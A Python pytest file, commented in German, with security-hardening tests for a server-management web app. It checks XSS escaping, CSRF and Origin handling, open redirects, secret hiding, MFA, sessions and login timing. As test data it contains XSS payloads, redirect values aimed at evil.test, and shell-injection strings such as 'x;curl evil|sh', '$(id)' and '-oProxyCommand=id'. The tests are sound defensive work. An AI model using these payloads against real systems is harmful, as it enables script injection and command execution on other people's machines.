"""Härtung Web/Anmeldung (Review): XSS, Token-Nebenwirkungen, Geheimnisse, 2FA, Sitzungen."""

from html.parser import HTMLParser

import pytest
from fastapi.testclient import TestClient

from conftest import enroll, make_report
from test_plans import create_plan, profiles  # noqa: F401  (Fixture)
from test_users import login, make_user


def test_confirm_texts_are_not_javascript(app, client, web):
    creds = enroll(client, "web01")
    a = TestClient(app)
    a.headers["Authorization"] = f"Bearer {creds['agent_token']}"
    rep = make_report("web01")
    rep["cron_command_edit"] = True
    rep["cron"] = [{"id": "x1", "kind": "crontab", "source": "/etc/crontab", "line": 1, "schedule": "0 3 * * *",
                    "user": "x');alert(document.cookie);//", "command": "/bin/true", "enabled": True}]
    a.post("/api/v1/agent/report", json=rep)
    page = web.get(f"/hosts/{creds['host_id']}?tab=cron").text
    assert "confirm('" not in page and "onsubmit=" not in page
    assert "data-confirm=\"Befehl ändern? Er läuft als x&#39;);alert(document.cookie);//.\"" in page


def test_plan_page_does_not_rearm_token(app, web, profiles):
    db = app.state.db
    pid = create_plan(web, profile="debian-13", hostname="db1", method="iso")
    db.execute("UPDATE host_plans SET enroll_token = '' WHERE id = ?", (pid,))
    make_user(web, "vera", "viewer")
    v = login(app, "vera", "langes-passwort-1")
    assert v.get(f"/plans/{pid}").status_code == 200
    assert db.get_plan(pid)["enroll_token"] == ""


def test_secrets_hidden_from_viewers(app, client, web, api, profiles):
    db = app.state.db
    creds = enroll(client, "web01")
    jid = db.create_job(creds["host_id"], "user_ensure", {"name": "kunde", "password_hash": "$6$salz$hash"}, "admin")
    make_user(web, "vera", "viewer")
    v = login(app, "vera", "langes-passwort-1")
    assert "$6$salz$hash" not in v.get(f"/api/v1/jobs/{jid}").text
    assert "$6$salz$hash" not in v.get("/api/v1/jobs").text
    assert "$6$salz$hash" in api.get(f"/api/v1/jobs/{jid}").text            # Admin sieht es
    prof = api.get("/api/v1/profiles/debian-13").json()
    prof["install"]["users"] = [{"name": "ops", "password_hash": "$6$x$geheim"}]
    api.put("/api/v1/profiles/debian-13", json=prof)
    assert "$6$x$geheim" not in v.get("/api/v1/profiles/debian-13").text


def test_plan_token_only_for_own_profile(app, client, web, profiles):
    db = app.state.db
    pid = create_plan(web, profile="debian-13", hostname="db1", method="iso")
    token = db.get_plan(pid)["enroll_token"]
    assert client.get(f"/provision/{token}/cloud-init/debian-13").status_code == 200
    assert client.get(f"/provision/{token}/cloud-init/rocky-9").status_code == 403


def test_mfa_required_blocks_personal_tokens(app, web):
    db = app.state.db
    make_user(web, "otto", "operator")
    o = login(app, "otto", "langes-passwort-1")
    import re
    token = re.search(r"(sc_[A-Za-z0-9_\-]+)", o.post("/account/tokens", data={"name": "t", "role": "operator",
                                                                               "days": "30"}).text).group(1)
    db.set_setting("mfa_required_role", "operator")
    api = TestClient(app)
    api.headers["Authorization"] = f"Bearer {token}"
    assert api.get("/api/v1/hosts").status_code == 403
    o2 = login(app, "otto", "langes-passwort-1")
    r = o2.post("/account/tokens", data={"name": "t2", "role": "operator", "days": "30"}, follow_redirects=False)
    assert "err=" in r.headers["location"]


def test_logout_invalidates_cookie_and_reserved_names(app, web):
    make_user(web, "otto", "operator")
    o = login(app, "otto", "langes-passwort-1")
    cookies = dict(o.cookies)
    o.post("/logout")
    stolen = TestClient(app, cookies=cookies)
    assert stolen.get("/", follow_redirects=False).status_code in (303, 307)
    r = web.post("/users", data={"username": "api", "password": "langes-passwort-1", "role": "operator"},
                 follow_redirects=False)
    assert "reserviert" in r.headers["location"] or "err=" in r.headers["location"]


def test_foreign_and_null_origin_are_rejected(app, web):
    """Schreibende Anfragen fremder Seiten: auch „Origin: null“ (sandbox-Rahmen) und auch ohne Cookie (Login-CSRF)."""
    form = {"theme": "dark"}
    for origin in ("null", "https://evil.test", "http://checker.testserver"):
        assert web.post("/account/theme", data=form, headers={"Origin": origin}).status_code == 403, origin
    assert web.post("/account/theme", data=form, headers={"Origin": "http://testserver"},
                    follow_redirects=False).status_code == 303
    fresh = TestClient(app)
    data = {"username": "admin", "password": "secret"}
    assert fresh.post("/login", data=data, headers={"Origin": "https://evil.test"}).status_code == 403
    assert not fresh.cookies
    assert fresh.post("/login", data=data, follow_redirects=False).status_code == 303     # ohne Origin wie bisher
    # mit Token und ohne Cookie: kann eine fremde Seite nicht auslösen
    r = TestClient(app).post("/api/v1/backups", headers={"Origin": "null", "Authorization": "Bearer falsch"})
    assert r.status_code == 401


def test_return_address_stays_on_server(app):
    from syschecker_server.security import local_path
    assert local_path("/hosts/1?tab=jobs#x") == "/hosts/1?tab=jobs#x"
    for bad in ("//evil.test", "/\\evil.test", "/\t/evil.test", "\\\\evil.test", "https://evil.test", "", None,
                "javascript:alert(1)", "/a\nb"):
        assert local_path(bad, "/x") == "/x", bad
    r = TestClient(app).post("/login", data={"username": "admin", "password": "secret", "next": "/\\evil.test"},
                             follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] in ("/", "/setup")   # frisch: Einrichtung


def test_old_password_hash_is_renewed_on_login(real_login_cost, app):
    import hashlib
    from syschecker_server import security
    db = app.state.db
    old = "pbkdf2$salz$" + hashlib.pbkdf2_hmac("sha256", b"secret", b"salz", 200_000).hex()       # Format bis 0.14.0
    db.execute("UPDATE users SET password_hash = ? WHERE username = 'admin'", (old,))
    before = db.get_user("admin")["session_gen"]
    c = TestClient(app)
    assert c.post("/login", data={"username": "admin", "password": "falsch"}).status_code == 200
    assert db.get_user("admin")["password_hash"] == old                       # falsches Passwort ändert nichts
    assert c.post("/login", data={"username": "admin", "password": "secret"}, follow_redirects=False).status_code == 303
    row = db.get_user("admin")
    assert row["password_hash"].startswith("pbkdf2$600000$") and row["session_gen"] == before
    assert security.verify_password("secret", row["password_hash"]) and not security.needs_rehash(row["password_hash"])
    for broken in ("", "x", "pbkdf2$a", "pbkdf2$x$a$b", "pbkdf2$0$a$b", "md5$a$b"):
        assert not security.verify_password("secret", broken)


def test_unknown_user_takes_as_long_as_known(real_login_cost, app, monkeypatch):
    from syschecker_server import web as webmod
    burned = []
    monkeypatch.setattr(webmod, "burn_password_time", burned.append)
    c = TestClient(app)
    c.post("/login", data={"username": "gibtsnicht", "password": "x"})
    assert burned == ["x"]
    c.post("/login", data={"username": "admin", "password": "y"})
    assert burned == ["x"]


def test_security_headers(app, web):
    page = web.get("/")
    assert "form-action 'self'" in page.headers["content-security-policy"]
    assert page.headers["x-content-type-options"] == "nosniff"
    r = web.get("/api/v1/hosts")
    assert r.headers["cache-control"] == "no-store" and r.headers["x-content-type-options"] == "nosniff"
    assert web.get("/static/style.css").headers["x-content-type-options"] == "nosniff"


def test_failed_logins_are_slowed_down(real_login_cost, app, monkeypatch):
    from syschecker_server import security
    waited = []
    monkeypatch.setattr(security.time, "sleep", waited.append)
    TestClient(app).post("/login", data={"username": "admin", "password": "falsch"})
    TestClient(app).post("/api/v1/auth/login", json={"username": "admin", "password": "falsch", "device_name": "x"})
    assert waited == [1.0, 1.0]


class _Handlers(HTMLParser):
    """Inhalt aller Ereignis-Attribute (onsubmit, onclick …) so, wie ihn der Browser ausführt (Entitäten aufgelöst)."""

    def __init__(self, page):
        super().__init__()
        self.code = []
        self.feed(page)

    def handle_starttag(self, tag, attrs):
        self.code += [v or "" for k, v in attrs if k.startswith("on")]


@pytest.mark.parametrize("value", ["');alert(1);//", '");alert(1);//', "\\');alert(1)//", "x' onfocus='alert(1)"])
def test_clients_filter_cannot_inject_script(web, value):
    """?filter=… landete im JavaScript des Export-Dialogs: HTML-Maskierung genügt dort nicht, der Browser löst sie vor
    dem Ausführen wieder auf."""
    r = web.get("/clients", params={"filter": value})
    assert r.status_code == 200
    handlers = _Handlers(r.text).code
    assert any("runExport(" in c for c in handlers) and not any("alert(1)" in c for c in handlers)


def test_export_dialog_masks_values_for_javascript():
    """Auch ohne Prüfung auf der Seite bleibt der Wert im Makro eine Zeichenkette."""
    from syschecker_server.web import templates
    macro = templates.env.get_template("_macros.html").module.export_dialog
    code = next(c for c in _Handlers(str(macro("client", "Clients", "x", "');alert(1);//"))).code if "runExport(" in c)
    assert "');" not in code and code.endswith("\\u0027);alert(1);//\")")


def test_ssh_command_contains_no_shell_characters(app, client, web):
    """Adresse und Benutzer im SSH-Befehl zum Kopieren meldet der Agent: Ein übernommener Host darf darüber nichts ins
    Terminal der Person bringen, die ihn einfügt."""
    creds = enroll(client, "web01")
    a = TestClient(app)
    a.headers["Authorization"] = f"Bearer {creds['agent_token']}"
    rep = make_report("web01")
    rep["fqdn"] = "x;curl evil|sh"
    rep["network"] = [{"iface": "eth0", "family": "inet", "address": "-oProxyCommand=id"},
                      {"iface": "eth0", "family": "inet", "address": "10.0.0.9$(id)"}]
    rep["users"] = [{"name": "$(id)", "uid": 1000, "login": True}, {"name": "-oX", "uid": 1001, "login": True},
                    {"name": "anna", "uid": 1002, "login": True}]
    url = f"/hosts/{creds['host_id']}"
    assert a.post("/api/v1/agent/report", json=rep).status_code == 200
    assert not app.state.db.get_host(creds["host_id"])["primary_ip"] and 'id="ssh-cmd"' not in web.get(url).text
    rep["network"].append({"iface": "eth0", "family": "inet", "address": "10.0.0.9"})
    a.post("/api/v1/agent/report", json=rep)
    page = web.get(url).text
    assert app.state.db.get_host(creds["host_id"])["primary_ip"] == "10.0.0.9"
    cmd = page.split('id="ssh-cmd"', 1)[1].split("</code>", 1)[0]
    assert cmd.endswith("ssh anna@10.0.0.9") and "<option>$(id)" not in page and "<option>-oX" not in page


def test_non_ascii_tokens_are_rejected_not_an_error(app, client):
    for path, method in (("/api/v1/hosts", "get"), ("/api/v1/agent/jobs", "get")):
        r = getattr(client, method)(path, headers={"Authorization": "Bearer tök€n".encode()})
        assert r.status_code == 401, path
    for token in ("tökén", "pl_ö", "ct_ü"):
        r = client.post("/api/v1/agent/enroll", json={"enroll_token": token, "machine_id": "m-1", "hostname": "x1"})
        assert r.status_code in (401, 403), token


@pytest.mark.parametrize("password", ["bitte-aendern", "ein-langes-passwort", "a-long-password"])
def test_example_password_is_not_accepted_as_admin_password(tmp_path, caplog, password):
    """Die Werte stehen öffentlich im Repository (.env.example, INSTALL.md)."""
    from syschecker_server.config import Settings
    from syschecker_server.main import create_app
    app = create_app(Settings(db_path=str(tmp_path / "x.db"), admin_password=password, secure_cookies=False,
                              require_https=False))
    r = TestClient(app).post("/login", data={"username": "admin", "password": password}, follow_redirects=False)
    assert "session" not in r.headers.get("set-cookie", "") and "Generiertes Passwort" in caplog.text
    assert password not in caplog.text
